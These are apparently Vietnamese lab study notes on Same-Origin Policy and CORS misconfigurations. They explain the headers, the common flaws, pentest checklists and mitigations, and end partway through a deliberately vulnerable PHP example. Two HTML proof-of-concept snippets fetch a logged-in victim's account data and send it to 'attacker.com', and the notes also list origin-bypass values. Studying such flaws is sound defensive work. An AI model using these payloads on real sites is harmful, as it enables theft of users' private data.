# CORS & SOP

## Task 2 - Same-Origin Policy

**Same-Origin Policy (SOP)** là chính sách quy định cách các trang web **tương tác với nhau trong trình duyệt**. Theo chính sách này, một script trên trang web này chỉ được **truy cập dữ liệu** của trang web khác nếu **cả hai trang có cùng origin**. "Origin" được xác định bằng **tổ hợp 3 thành phần: URI scheme (giao thức), hostname và port**. Hình dưới đây minh hoạ cấu trúc đầy đủ của một URL (không phải request nào cũng dùng hết các thành phần này).


```
  https://  user:pass@  www.test.com  :8080  /path/page.html  ?id=1  #section
  └scheme┘  └userinfo┘  └─hostname──┘ └port┘ └────path─────┘ └query┘ └fragment┘
  └──────────────── ORIGIN = scheme + hostname + port ───────┘
```

Chính sách này được thiết kế để **ngăn script độc hại trên một trang truy cập dữ liệu nhạy cảm** trên một trang web khác thông qua trình duyệt.

#### Ví dụ về SOP

- **Cùng domain, khác port:** Script từ `https://test.com:80` có thể truy cập dữ liệu từ `https://test.com:80/about`, vì cả hai có **cùng giao thức, domain và port**. Tuy nhiên, script đó **không thể** truy cập dữ liệu từ `https://test.com:8080` do **khác port**.
- **Tương tác HTTP/HTTPS:** Script chạy trên `http://test.com` (HTTP không bảo mật) **không được phép** truy cập tài nguyên trên `https://test.com` (HTTPS bảo mật), dù chung domain, vì **giao thức khác nhau**.

#### Những hiểu lầm phổ biến (Common Misconceptions)

- **Phạm vi của SOP:** Nhiều người hiểu lầm rằng SOP **chỉ áp dụng cho script**. Thực tế, SOP áp dụng cho **mọi khía cạnh của trang web**, bao gồm ảnh nhúng, stylesheet và frame, giới hạn cách các tài nguyên này tương tác dựa trên origin của chúng.
- **SOP chặn mọi tương tác cross-origin:** Một hiểu lầm khác là SOP **chặn hoàn toàn** mọi tương tác cross-origin. Dù SOP có giới hạn một số tương tác cụ thể, các ứng dụng web hiện đại thường dùng nhiều kỹ thuật (như **CORS**, **postMessage**, ...) để cho phép giao tiếp cross-origin một cách **an toàn và có kiểm soát**.
- **Cùng domain nghĩa là cùng origin:** Nhiều người nghĩ hai URL chung domain thì cùng origin. Tuy nhiên SOP còn xét cả **giao thức và port**, nên hai URL cùng domain nhưng khác giao thức hoặc khác port vẫn là **khác origin**.

#### Quy trình ra quyết định của SOP (SOP Decision Process)

```
        Request tới tài nguyên
                 │
        Protocol giống nhau? ──Không──► BLOCKED
                 │ Có
        Hostname giống nhau? ──Không──► BLOCKED
                 │ Có
        Port giống nhau? ──────Không──► BLOCKED
                 │ Có
              ALLOWED
```

Sơ đồ trên minh hoạ trình tự các bước kiểm tra mà trình duyệt thực hiện theo SOP: đầu tiên kiểm tra **giao thức** có khớp không, tiếp theo là **hostname**, cuối cùng là **port**. Nếu **cả ba đều khớp**, tài nguyên được cho phép; ngược lại sẽ bị chặn. Sơ đồ này đơn giản hoá khái niệm để dễ hiểu và dễ nhớ hơn.

---

### Những điều học được

- **Origin = scheme + hostname + port.** Chỉ cần **1 trong 3** khác là đã khác origin. Path, query, fragment **không** ảnh hưởng đến origin.
- **Bảng so sánh nhanh** (so với `https://test.com`):
  | URL | Cùng origin? | Lý do |
  |---|---|---|
  | `https://test.com/about` | ✅ | Chỉ khác path |
  | `https://test.com:443/x?id=1` | ✅ | 443 là port mặc định của HTTPS |
  | `http://test.com` | ❌ | Khác scheme |
  | `https://test.com:8080` | ❌ | Khác port |
  | `https://www.test.com` | ❌ | Khác hostname (subdomain cũng tính là khác) |
  | `https://api.test.com` | ❌ | Khác hostname |
- **Mục đích của SOP:** ngăn trang độc hại (ví dụ `evil.com`) dùng trình duyệt của nạn nhân — vốn đang đăng nhập và có cookie — để **đọc dữ liệu** từ trang khác (ví dụ `bank.com`).
- **SOP không chặn tất cả:** có các cơ chế "mở cửa" có kiểm soát như **CORS**, **postMessage**, JSONP (cũ)... → chính những cơ chế này nếu **cấu hình sai** sẽ trở thành bề mặt tấn công (đây là trọng tâm của các task sau về CORS).
- **Thứ tự kiểm tra:** Protocol → Hostname → Port. Cả 3 khớp → Allowed, còn lại → Blocked.

### Lưu ý

- **Port mặc định được ngầm hiểu:** `https://test.com` ≡ `https://test.com:443`, `http://test.com` ≡ `http://test.com:80` → trình duyệt coi chúng là **cùng origin**.
- **SOP chủ yếu chặn việc ĐỌC, không chặn việc GỬI:**
  - Trình duyệt vẫn cho phép **nhúng** tài nguyên cross-origin (`<img>`, `<script src>`, `<link rel=stylesheet>`, `<iframe>`, submit `<form>`) — nhưng script của trang **không đọc được nội dung** của chúng (không đọc pixel ảnh vẽ lên canvas, không đọc DOM của iframe khác origin, không đọc response của `fetch`/XHR).
  - Request cross-origin **vẫn được gửi đi** và server **vẫn xử lý** — chỉ là response bị trình duyệt chặn không cho JS đọc. Đây là lý do **CSRF vẫn khả thi** dù có SOP (xem [CSRF.md](CSRF.md)).
  - Vì vậy câu "SOP áp dụng cho mọi thứ, kể cả ảnh, stylesheet, frame" trong bài nên hiểu là: SOP giới hạn **khả năng tương tác/đọc** với các tài nguyên đó, chứ không cấm nhúng chúng.
- **SOP là cơ chế của trình duyệt**, không phải của server. Các công cụ như `curl`, Burp Suite, Postman **không bị SOP ràng buộc** → khi pentest, SOP chỉ quan trọng trong kịch bản tấn công **qua trình duyệt của nạn nhân**.
- **Subdomain là khác origin**, nhưng **cookie** có thể được chia sẻ giữa các subdomain (nếu đặt `Domain=.test.com`). Đừng nhầm phạm vi cookie với phạm vi SOP — một subdomain bị XSS/takeover có thể ảnh hưởng tới domain chính qua cookie.
- **Góc nhìn pentest:** khi gặp ứng dụng có API ở domain khác (`api.test.com`) hoặc frontend SPA gọi backend khác origin → chắc chắn có cơ chế nới lỏng SOP (thường là **CORS**) → kiểm tra header `Access-Control-Allow-Origin`, `Access-Control-Allow-Credentials` để tìm cấu hình sai.

---

## Task 3 - Cross-Origin Resource Sharing

**Cross-Origin Resource Sharing (CORS)** là cơ chế được định nghĩa bằng các **HTTP header**, cho phép server chỉ định cách tài nguyên của mình được request từ **các origin khác**. Trong khi SOP mặc định giới hạn trang web chỉ request tới cùng domain, CORS cho phép server **khai báo các ngoại lệ** cho chính sách này, để trang web có thể request tài nguyên từ domain khác **trong những điều kiện được kiểm soát**.

CORS hoạt động thông qua một tập HTTP header mà **server gửi kèm trong response** cho trình duyệt. Các header này cho trình duyệt biết **chính sách CORS** của server: origin nào được phép truy cập tài nguyên, HTTP method nào được phép, và có được gửi kèm **credentials** (thông tin xác thực) hay không. Cần lưu ý rằng **server không chặn hay cho phép request dựa trên CORS**; server vẫn **xử lý request** bình thường và chỉ thêm CORS header vào response. Sau đó **trình duyệt** đọc các header này và **thực thi chính sách CORS** bằng cách cho phép hoặc từ chối JavaScript của trang web truy cập vào response, theo các quy tắc đã khai báo.

#### Các HTTP header liên quan đến CORS

- **`Access-Control-Allow-Origin`:** chỉ định domain nào được phép truy cập tài nguyên. Ví dụ `Access-Control-Allow-Origin: example.com` chỉ cho phép request từ `example.com`.
- **`Access-Control-Allow-Methods`:** chỉ định các HTTP method (GET, POST, ...) được dùng trong request.
- **`Access-Control-Allow-Headers`:** cho biết những HTTP header nào được dùng trong request thật (actual request).
- **`Access-Control-Max-Age`:** xác định kết quả của **preflight request** được cache trong bao lâu.
- **`Access-Control-Allow-Credentials`:** cho trình duyệt biết có được **cho JavaScript phía frontend đọc response** hay không khi request gửi kèm credentials như **cookie, HTTP authentication** hoặc **chứng chỉ SSL phía client**. Nếu header này là `true`, trình duyệt được phép truy cập response từ server khi request có kèm credentials. Lưu ý: khi dùng header này, `Access-Control-Allow-Origin` **không được đặt là `*`** mà phải chỉ định **một domain cụ thể** để đảm bảo an toàn.

#### Các trường hợp thường dùng CORS

- **API và Web Service:** khi ứng dụng web ở domain này cần truy cập API ở domain khác. Ví dụ frontend tại `example-client.com` cần lấy dữ liệu từ `example-api.com`.
- **Content Delivery Network (CDN):** nhiều website dùng CDN để tải thư viện như jQuery hoặc font. CORS giúp chia sẻ các tài nguyên này giữa nhiều domain một cách an toàn.
- **Web Font:** để dùng web font giữa các domain khác nhau, phải cấu hình CORS header, cho phép website tải font từ một nơi tập trung.
- **Plugin/Widget bên thứ ba:** bật các tính năng như nút mạng xã hội hoặc chatbot từ nguồn bên ngoài trên website.
- **Xác thực người dùng đa domain:** các dịch vụ **SSO (single sign-on)** hoặc dùng token (như **OAuth**) để xác thực người dùng trên nhiều domain dựa vào CORS để trao đổi dữ liệu xác thực một cách an toàn.

#### Simple Request và Preflight Request

Có 2 loại request chính trong CORS: **simple request** và **preflight request**.

**Simple Request:** là các request thoả mãn một số tiêu chí của CORS để được coi là "đơn giản". Chúng được xử lý gần giống request cùng origin, kèm một số giới hạn. Một request được coi là simple nếu:
- Dùng method **GET, HEAD** hoặc **POST**;
- Với POST, header `Content-Type` phải là một trong: `application/x-www-form-urlencoded`, `multipart/form-data`, hoặc `text/plain`;
- **Không có custom header** nằm ngoài danh sách an toàn của CORS (CORS-safelisted).

Simple request được **gửi thẳng tới server** kèm header `Origin`, và response sẽ chịu sự kiểm soát của chính sách CORS dựa trên header `Access-Control-Allow-Origin`. Điều quan trọng là **cookie và dữ liệu HTTP authentication vẫn được gửi kèm** trong simple request nếu trước đó site đã đặt các credentials này, **kể cả khi** `Access-Control-Allow-Credentials` không phải `true`.

**Preflight Request:** là các request CORS mà trình duyệt **"kiểm tra trước"** bằng một request **`OPTIONS`** trước khi gửi request thật, để chắc chắn server chấp nhận request đó theo chính sách CORS. Preflight được kích hoạt khi request **không đủ điều kiện là simple request**, ví dụ:
- Dùng method khác GET, HEAD, POST (như PUT, DELETE, PATCH);
- POST với `Content-Type` khác các giá trị cho phép (ví dụ `application/json`);
- Có custom header (ví dụ `Authorization`, `X-Requested-With`).

Request `OPTIONS` của preflight chứa các header như **`Access-Control-Request-Method`** và **`Access-Control-Request-Headers`**, cho biết method và custom header của request thật. Server phải trả lời với các CORS header phù hợp như `Access-Control-Allow-Methods`, `Access-Control-Allow-Headers` và `Access-Control-Allow-Origin` để cho biết request thật được phép. Nếu preflight thành công, trình duyệt sẽ gửi request thật, **kèm credentials** nếu `Access-Control-Allow-Credentials` là `true`.

#### Quy trình của một CORS Request

```
  Browser ──── HTTP request (kèm header Origin) ────► Server
                                                        │
                                  Origin có trong danh sách cho phép?
                                     │ Có                         │ Không
                                     ▼                            ▼
              Response kèm Access-Control-Allow-Origin     Response không có / sai ACAO
                                     │                            │
                                     ▼                            ▼
                     Browser cho JS đọc response        Browser CHẶN JS đọc response
```

Sơ đồ trên mô tả quy trình cơ bản của một CORS request:

1. Trình duyệt gửi HTTP request tới server.
2. Server kiểm tra header `Origin` với danh sách các origin được phép.
3. Nếu origin được phép, server trả về response kèm header `Access-Control-Allow-Origin` phù hợp.
4. Nếu origin không được phép, trình duyệt sẽ **chặn** cross-origin request.

---

### Những điều học được

- **CORS = cách server "nới lỏng" SOP một cách có kiểm soát.** Server khai báo, **trình duyệt thực thi**.
- **Ai làm gì:**
  | Thành phần | Vai trò |
  |---|---|
  | Trình duyệt | Gắn header `Origin`, gửi preflight nếu cần, đọc CORS header và quyết định JS có được đọc response hay không |
  | Server | Xử lý request bình thường, trả về CORS header thể hiện chính sách |
  | JavaScript của trang | Chỉ đọc được response nếu trình duyệt cho phép |
- **Bảng header CORS:**
  | Header | Hướng | Ý nghĩa |
  |---|---|---|
  | `Origin` | Request | Origin của trang gửi request (do trình duyệt tự gắn) |
  | `Access-Control-Request-Method` | Request (preflight) | Method của request thật |
  | `Access-Control-Request-Headers` | Request (preflight) | Custom header của request thật |
  | `Access-Control-Allow-Origin` | Response | Origin được phép đọc response |
  | `Access-Control-Allow-Methods` | Response | Method được phép |
  | `Access-Control-Allow-Headers` | Response | Header được phép |
  | `Access-Control-Allow-Credentials` | Response | Cho phép đọc response khi có cookie/credentials |
  | `Access-Control-Max-Age` | Response | Thời gian cache kết quả preflight |
- **Simple vs Preflight:**
  | | Simple request | Preflight request |
  |---|---|---|
  | Method | GET, HEAD, POST | Method khác (PUT, DELETE, PATCH...) |
  | Content-Type (POST) | `x-www-form-urlencoded`, `multipart/form-data`, `text/plain` | Giá trị khác, ví dụ `application/json` |
  | Custom header | Không có | Có (`Authorization`, `X-...`) |
  | Gửi `OPTIONS` trước? | Không, gửi thẳng | Có |
  | Server xử lý request thật trước khi trình duyệt kiểm tra CORS? | **Có** | Không (chỉ khi preflight qua) |
- **`*` và credentials không đi cùng nhau:** `Access-Control-Allow-Origin: *` + `Access-Control-Allow-Credentials: true` là **không hợp lệ**, trình duyệt sẽ chặn.

### Lưu ý

- **Ví dụ `Access-Control-Allow-Origin: example.com` trong bài chưa chuẩn:** giá trị phải là **origin đầy đủ**, ví dụ `https://example.com` (có scheme, và có port nếu không phải port mặc định). Header này cũng **chỉ nhận một origin** hoặc `*` (hoặc `null`), không nhận danh sách nhiều domain → server muốn cho nhiều origin thì phải **đọc `Origin` của request rồi trả ngược lại**. Đây chính là chỗ hay bị code sai.
- **CORS không phải cơ chế bảo vệ server, mà là cơ chế nới lỏng SOP.** CORS chặn việc **đọc** response, không chặn việc **gửi** request. Với simple request, server **đã xử lý xong** (đổi mật khẩu, chuyển tiền...) rồi trình duyệt mới chặn đọc response → CORS **không chống được CSRF**.
- **Sơ đồ trong bài đơn giản hoá quá:** bước 4 ghi "trình duyệt chặn request", thực tế với simple request thì request **đã tới server rồi**, trình duyệt chỉ chặn **JS đọc response**. Chỉ với preflight bị từ chối thì request thật mới **không được gửi đi**.
- **Về cookie trong simple request:** cookie được gửi kèm khi JS dùng `credentials: 'include'` (fetch) hoặc `withCredentials = true` (XHR). Nếu response không có `Access-Control-Allow-Credentials: true` thì cookie **vẫn được gửi** nhưng JS **không đọc được response**. Ngoài ra, trình duyệt hiện đại mặc định cookie là **`SameSite=Lax`** → cookie Lax **không** được gửi trong fetch/XHR cross-site, nên khai thác CORS có credentials thường cần cookie đặt `SameSite=None; Secure`.
- **Preflight không bao giờ mang cookie.** Server phải trả lời `OPTIONS` mà không cần xác thực; nếu server bắt đăng nhập cho `OPTIONS` thì preflight sẽ fail.
- **Không phải header nào cũng đọc được:** mặc định JS chỉ đọc được một số response header "an toàn"; muốn đọc header khác thì server phải khai báo thêm `Access-Control-Expose-Headers`.
- **Nên có `Vary: Origin`** khi server trả ACAO động theo Origin, nếu không cache/CDN có thể trả response của origin này cho origin khác.
- **Góc nhìn pentest — các lỗi cấu hình CORS hay gặp** (dùng Burp: thêm/sửa header `Origin` rồi xem response):
  | Thử gửi `Origin:` | Response có vấn đề | Lỗi |
  |---|---|---|
  | `https://evil.com` | `ACAO: https://evil.com` + `ACAC: true` | **Phản chiếu Origin tuỳ ý** → nghiêm trọng nhất, đọc được dữ liệu của nạn nhân |
  | `null` | `ACAO: null` + `ACAC: true` | **Tin origin `null`** → khai thác bằng iframe sandbox / `data:` URI |
  | `https://target.com.evil.com`, `https://eviltarget.com` | Được chấp nhận | **Regex/so khớp chuỗi sai** (startsWith, endsWith, contains) |
  | `https://abc.target.com` | Được chấp nhận | **Tin mọi subdomain** → chỉ cần 1 subdomain bị XSS/takeover là khai thác được |
  | `http://target.com` | Được chấp nhận | **Tin cả HTTP** → attacker ở vị trí MITM có thể khai thác |
  | Bất kỳ | `ACAO: *` trên API nội bộ/trả dữ liệu nhạy cảm | Lộ dữ liệu không cần xác thực (ví dụ API trong mạng nội bộ) |
- **PoC kinh điển khi Origin bị phản chiếu kèm credentials:**
  ```html
  <script>
    fetch("https://target.com/api/account", { credentials: "include" })
      .then(r => r.text())
      .then(d => fetch("https://attacker.com/log?d=" + encodeURIComponent(d)));
  </script>
  ```
  Nạn nhân đang đăng nhập `target.com` mở trang này → dữ liệu tài khoản bị gửi về `attacker.com`.
- **Cách phòng chống:** dùng **whitelist cứng** các origin tin cậy và so khớp **chính xác cả chuỗi**; không phản chiếu Origin tuỳ ý; không tin `null`; chỉ bật `Allow-Credentials` khi thật sự cần; không dùng `*` cho dữ liệu nhạy cảm; thêm `Vary: Origin`.

---

## Task 4 - Access-Control-Allow-Origin Header

Header **`Access-Control-Allow-Origin` (ACAO)** là thành phần **cốt lõi** của chính sách CORS. Server dùng header này để cho biết tài nguyên trên website **có được truy cập bởi trang web từ origin khác hay không**. Header này nằm trong **HTTP response** do server trả về.

Khi trình duyệt thực hiện một cross-origin request, nó sẽ đưa **origin của trang gửi request** vào HTTP request (header `Origin`). Server sau đó kiểm tra origin này với chính sách CORS của mình. Nếu origin được phép, server thêm header `Access-Control-Allow-Origin` vào response, với giá trị là **origin được phép** hoặc **wildcard (`*`)**, nghĩa là cho phép mọi origin.

#### Các kiểu cấu hình ACAO

- **Một origin (Single Origin):**
  - **Cấu hình:** `Access-Control-Allow-Origin: https://example.com`
  - **Ý nghĩa:** chỉ cho phép request đến từ `https://example.com`. Đây là cấu hình **an toàn**, vì chỉ giới hạn truy cập cho một origin đã biết và tin cậy.
- **Nhiều origin (Multiple Origins):**
  - **Cấu hình:** được đặt **động** dựa trên một danh sách các origin được phép.
  - **Ý nghĩa:** cho phép request từ một tập origin cụ thể. Linh hoạt hơn kiểu một origin, nhưng cần **quản lý cẩn thận** để đảm bảo chỉ những origin tin cậy mới nằm trong danh sách.
- **Wildcard Origin:**
  - **Cấu hình:** `Access-Control-Allow-Origin: *`
  - **Ý nghĩa:** cho phép request từ **bất kỳ origin nào**. Đây là cấu hình **kém an toàn nhất**, cần dùng thận trọng. Chỉ phù hợp với tài nguyên **công khai**, không chứa thông tin nhạy cảm.
- **Kèm credentials (With Credentials):**
  - **Cấu hình:** `Access-Control-Allow-Origin` đặt là **một origin cụ thể** (không được dùng wildcard), kèm `Access-Control-Allow-Credentials: true`.
  - **Ý nghĩa:** cho phép gửi kèm **credentials** như cookie và dữ liệu HTTP authentication trong cross-origin request. Tuy nhiên cần lưu ý: trình duyệt **vẫn gửi cookie và dữ liệu xác thực** mà không cần header `Access-Control-Allow-Credentials` đối với **simple request** như một số request GET và POST. Với **preflight request** (dùng method khác GET/POST hoặc có custom header), header `Access-Control-Allow-Credentials` **phải là `true`** thì trình duyệt mới gửi credentials.

#### Luồng xử lý ACAO (ACAO Flow)

```
                 Server nhận HTTP request
                            │
             Request có header Origin không?
                 │ Không                 │ Có
                 ▼                       ▼
   ACAO: *              Origin có trong danh sách cho phép?
                              │ Có                    │ Không
                              ▼                       ▼
            ACAO: <origin đó>          Không đặt ACAO → từ chối truy cập
```

Sơ đồ trên mô tả **quy trình phía server (đã đơn giản hoá)** để quyết định giá trị header `Access-Control-Allow-Origin`. Đầu tiên server kiểm tra HTTP request **có chứa origin** hay không. Nếu không, server đặt wildcard (`*`). Nếu có origin, server kiểm tra origin đó **có nằm trong danh sách được phép** không. Nếu có, server đặt header ACAO là **chính origin đó**; ngược lại server **không đặt header ACAO**, đồng nghĩa với việc **từ chối truy cập**. Sơ đồ giúp hình dung quá trình ra quyết định đằng sau việc triển khai chính sách CORS.

---

### Những điều học được

- **ACAO là header response**, do server đặt; header `Origin` là header request, do **trình duyệt tự gắn** (JS không sửa được).
- **4 kiểu cấu hình ACAO:**
  | Kiểu | Ví dụ | Mức an toàn | Dùng khi |
  |---|---|---|---|
  | Một origin | `ACAO: https://example.com` | Cao | Chỉ một frontend tin cậy |
  | Nhiều origin (động) | Trả về Origin nếu nằm trong whitelist | Phụ thuộc cách code | Nhiều frontend/domain |
  | Wildcard | `ACAO: *` | Thấp | Tài nguyên công khai (CDN, font, API public) |
  | Kèm credentials | `ACAO: https://example.com` + `ACAC: true` | Phụ thuộc origin được tin | Cần cookie/session cross-origin |
- **"Nhiều origin" không có nghĩa là ghi nhiều giá trị vào header.** ACAO chỉ chứa **một** origin → server phải đọc `Origin` của request, so với whitelist, rồi **trả ngược lại** chính origin đó.
- **Không đặt ACAO = từ chối:** server không trả lỗi, chỉ là thiếu header → trình duyệt không cho JS đọc response.

### Lưu ý

- **Đoạn "With Credentials" trong bài dễ gây hiểu sai:**
  - Việc **gửi** cookie hay không do **JS phía client** quyết định (`fetch(..., {credentials: "include"})` hoặc `xhr.withCredentials = true`), **không** phải do header ACAC. Còn ACAC quyết định JS có **đọc được response** hay không.
  - Với **simple request**: cookie được gửi luôn, server xử lý luôn; nếu thiếu `ACAC: true` thì chỉ là JS **không đọc được** response.
  - Với **preflight**: request `OPTIONS` **không mang cookie**; response của preflight phải có `ACAC: true` (và ACAO cụ thể) thì trình duyệt mới gửi **request thật kèm cookie**.
  - Cookie còn bị giới hạn bởi **SameSite** (mặc định `Lax`) → muốn được gửi cross-site qua fetch/XHR, cookie phải là `SameSite=None; Secure`.
- **Sơ đồ "không có Origin → đặt `*`" không phải cách làm chuẩn**, chỉ là ví dụ minh hoạ. Request không có `Origin` thường là request cùng origin (GET) hoặc từ công cụ không phải trình duyệt (curl, Burp) → không cần CORS header. Đặt `*` mặc định là thói quen xấu, có thể vô tình mở API ra cho mọi origin.
- **Wildcard không dùng một phần được:** `ACAO: https://*.example.com` là **không hợp lệ**. Chỉ có `*` (toàn bộ), một origin cụ thể, hoặc `null`.
- **`*` vẫn có thể nguy hiểm dù không có credentials:** nếu API **nội bộ** (intranet, `localhost`, `192.168.x.x`) trả `ACAO: *`, trang của attacker có thể dùng trình duyệt của nhân viên (đang ở trong mạng nội bộ) để **đọc dữ liệu nội bộ** — trình duyệt nạn nhân trở thành "proxy".
- **Kiểu "nhiều origin" là nơi hay sinh lỗi nhất**, vì logic kiểm tra whitelist do dev tự viết:
  | Code kiểm tra sai | Origin bypass |
  |---|---|
  | `origin.endsWith("example.com")` | `https://evilexample.com` |
  | `origin.startsWith("https://example.com")` | `https://example.com.evil.com` |
  | `origin.includes("example.com")` | `https://example.com.evil.com`, `https://evil.com/?example.com` |
  | Regex `^https://.*example.com$` (không escape dấu `.`) | `https://evil-exampleXcom` ... |
  | Cho phép `null` trong whitelist | Request từ iframe sandbox / `data:` URI |
  | Không có whitelist, trả lại mọi Origin | Bất kỳ origin nào |
- **Cách kiểm thử nhanh trong Burp Repeater:** gửi lại request tới endpoint nhạy cảm, lần lượt sửa header `Origin` thành các giá trị trong bảng trên, rồi xem response có trả `Access-Control-Allow-Origin` khớp với origin vừa gửi và có `Access-Control-Allow-Credentials: true` không. Nếu cả hai đều có → khả năng cao khai thác được.
- **Phòng chống:** so khớp **chính xác toàn bộ chuỗi** origin với whitelist (so sánh bằng `===`, không dùng `includes/startsWith/endsWith`); escape đúng regex và neo `^...$`; không đưa `null` vào whitelist; chỉ dùng `*` cho dữ liệu thật sự công khai; thêm `Vary: Origin` khi trả ACAO động.

---

## Task 5 - Common CORS Misconfigurations

Cấu hình CORS sai có thể tạo ra **lỗ hổng bảo mật nghiêm trọng** trong ứng dụng web. Hiểu rõ các lỗi cấu hình phổ biến này là điều rất quan trọng với cả **developer** lẫn **người làm bảo mật**. Phần này sẽ tìm hiểu một số lỗi cấu hình điển hình và cách chúng bị khai thác.

- **Null Origin Misconfiguration (tin origin `null`):** xảy ra khi server **chấp nhận request từ origin `null`**. Điều này có thể xảy ra khi request không xuất phát từ một môi trường trình duyệt tiêu chuẩn, ví dụ từ một **file (`file://`)** hoặc một **data URL**. Attacker có thể tạo một **email phishing** chứa link tới file HTML độc hại. Khi nạn nhân mở file, file đó có thể gửi request tới server có lỗ hổng, và server **chấp nhận sai** vì coi đó là request đến từ origin `null`. Server cần được cấu hình để **kiểm tra rõ ràng và không tin origin `null`**, trừ khi thật sự cần thiết và hiểu rõ rủi ro.
- **Bad Regex in Origin Checking (regex kiểm tra origin sai):** regular expression được cấu hình không đúng khi kiểm tra origin có thể dẫn đến việc **chấp nhận request từ các origin ngoài ý muốn**. Ví dụ regex `/example.com$/` sẽ **vô tình cho phép** `badexample.com`. Attacker có thể đăng ký một domain khớp với regex lỗi đó và dựng một site độc hại để gửi request tới server mục tiêu. Một ví dụ regex tồi khác liên quan đến **subdomain**: nếu cho phép các domain **bắt đầu bằng** `example.com`, attacker có thể dùng `example.com.attacker123.com`. Ứng dụng cần đảm bảo các regex dùng để kiểm tra origin được **test kỹ** và **đủ chặt** để loại bỏ các trường hợp khớp ngoài ý muốn.
- **Trusting Arbitrary Supplied Origin (tin mọi origin được gửi lên):** một số server được cấu hình để **trả lại (echo) nguyên giá trị header `Origin`** vào header `Access-Control-Allow-Origin` của response, thực chất là **cho phép mọi origin**. Attacker có thể tạo HTTP request tuỳ chỉnh với origin do mình kiểm soát. Vì server echo lại origin này, site của attacker có thể **vượt qua giới hạn của SOP**. Thay vì echo origin, hãy **duy trì một allowlist** các origin được phép và kiểm tra theo danh sách đó.

#### Xử lý kiểm tra origin an toàn (Secure Handling of Origin Checks)

```
                 Request có header Origin
                            │
                  Origin == "null" ? ──Có──► TỪ CHỐI
                            │ Không
             Origin có trong allowlist? ──Không──► TỪ CHỐI
                            │ Có
           ACAO: <origin đó> → tiếp tục xử lý request
```

Sơ đồ trên mô tả **cách tiếp cận an toàn** khi xử lý CORS request. Đầu tiên server kiểm tra origin có phải là `null` không và **từ chối** nếu đúng. Nếu không, server kiểm tra origin có nằm trong **allowlist định sẵn** không. Nếu có, server đặt `Access-Control-Allow-Origin` bằng chính origin đó và tiếp tục xử lý request. Ngược lại, server **từ chối request**, đảm bảo chỉ các origin trong allowlist mới được phép. Cách này giảm thiểu rủi ro của các lỗ hổng liên quan đến CORS.

> **Ghi chú:** Cần hiểu rằng "bảo mật" trong cấu hình CORS **phụ thuộc rất nhiều vào ngữ cảnh**. Dù dùng allowlist và từ chối các origin không được khai báo giúp tăng bảo mật, vẫn có những trường hợp đặt `Access-Control-Allow-Origin: *` (cho phép mọi origin) là lựa chọn **hợp lệ và an toàn**. Ví dụ: các tài nguyên **công khai**, **không chứa thông tin nhạy cảm** và **không dựa vào cookie hay token xác thực** để kiểm soát truy cập có thể dùng ACAO wildcard một cách an toàn.

---

### Những điều học được

- **3 lỗi cấu hình CORS phổ biến:**
  | Lỗi | Server làm gì | Attacker khai thác bằng |
  |---|---|---|
  | Tin origin `null` | `Origin: null` → `ACAO: null` | Iframe sandbox, `data:` URL, file HTML local |
  | Regex sai | `/example.com$/`, `^example.com...` | Đăng ký domain khớp regex: `badexample.com`, `example.com.attacker123.com` |
  | Echo mọi origin | `ACAO: <Origin của request>` | Bất kỳ domain nào attacker sở hữu |
- **Cách kiểm tra an toàn:** loại `null` → so với **allowlist** → khớp thì trả ACAO đúng origin đó, không khớp thì không trả.
- **`*` không phải lúc nào cũng xấu:** an toàn nếu tài nguyên **công khai** và **không dùng cookie/token** để phân quyền. Câu hỏi đúng khi đánh giá là: *"Response này có chứa dữ liệu mà attacker không nên đọc được không?"*
- **Mức độ nghiêm trọng** chỉ cao khi lỗi cấu hình đi kèm `Access-Control-Allow-Credentials: true` **và** endpoint trả dữ liệu nhạy cảm (thông tin tài khoản, API key, CSRF token...).

### Lưu ý

- **Origin `null` thực tế đến từ đâu:**
  - Trang trong **`<iframe sandbox>`** (không có `allow-same-origin`) → cách khai thác **phổ biến và ổn định nhất**.
  - Trang mở từ **`data:` URL**.
  - File mở bằng **`file://`** (tuỳ trình duyệt).
  - Request bị **redirect qua origin khác** trong một số trường hợp.
  
  Kịch bản "gửi file HTML qua email" trong bài ít thực tế hơn, vì file local thường **không mang cookie** của site mục tiêu (do SameSite). Attacker thường nhúng **iframe sandbox** vào trang web của mình.
- **PoC khai thác origin `null`:**
  ```html
  <iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="<script>
    fetch('https://target.com/api/account', { credentials: 'include' })
      .then(r => r.text())
      .then(d => location = 'https://attacker.com/log?d=' + encodeURIComponent(d));
  </script>"></iframe>
  ```
  Script trong iframe sandbox có origin `null` → nếu server trả `ACAO: null` + `ACAC: true` thì đọc được dữ liệu.
- **Regex `/example.com$/` còn một lỗi nữa ngoài thiếu `^`:** dấu `.` **không được escape** nên khớp mọi ký tự → `exampleXcom` cũng qua. Regex đúng: `/^https:\/\/(www\.)?example\.com$/`.
- **Câu "attacker tạo HTTP request với origin tuỳ ý" trong bài cần hiểu đúng:** attacker **không sửa được** header `Origin` trong trình duyệt của nạn nhân. Header `Origin` luôn do trình duyệt tự gắn = origin của trang attacker (ví dụ `https://attacker.com`). Lỗi nằm ở chỗ server echo lại giá trị đó. Việc sửa `Origin` bằng Burp/curl chỉ là để **phát hiện** lỗi, không phải để khai thác.
- **Tin subdomain cũng là rủi ro:** allowlist `*.example.com` an toàn hơn echo mọi origin, nhưng nếu một subdomain bị **XSS** hoặc **subdomain takeover**, attacker sẽ chạy code từ origin được tin cậy → đọc được dữ liệu cross-origin hợp lệ.
- **Sơ đồ "từ chối request":** thực tế server thường chỉ cần **không trả ACAO** (trình duyệt sẽ tự chặn JS đọc). Trả lỗi 403 cho origin lạ là bảo vệ thêm, giúp chặn cả **tác dụng phụ** của simple request (thay đổi dữ liệu).
- **Checklist pentest CORS:**
  1. Tìm endpoint trả dữ liệu nhạy cảm và dùng cookie để xác thực.
  2. Trong Burp Repeater, thêm/sửa `Origin` lần lượt: `https://attacker.com`, `null`, `https://target.com.attacker.com`, `https://attackertarget.com`, `http://target.com`, `https://sub.target.com`.
  3. Xem response có trả **ACAO khớp origin vừa gửi** và **`ACAC: true`** không.
  4. Nếu có → viết PoC (`fetch` với `credentials: 'include'`), kiểm tra cookie có `SameSite=None` để PoC chạy được thật trên trình duyệt.

---

## Task 7 - Arbitrary Origin

### Bản dịch

Khai thác lỗ hổng **Arbitrary Origin** tương đối dễ so với các lỗ hổng CORS khác, vì ứng dụng **chấp nhận cross-origin request từ bất kỳ domain nào**. Ví dụ, dưới đây là đoạn code có lỗ hổng của `http://corssop.thm/arbitrary.php`:

```php
if (isset($_SERVER['HTTP_ORIGIN'])){
    header("Access-Control-Allow-Origin: ".$_SERVER['HTTP_ORIGIN']."");
    header('Access-Control-Allow-Credentials: true');
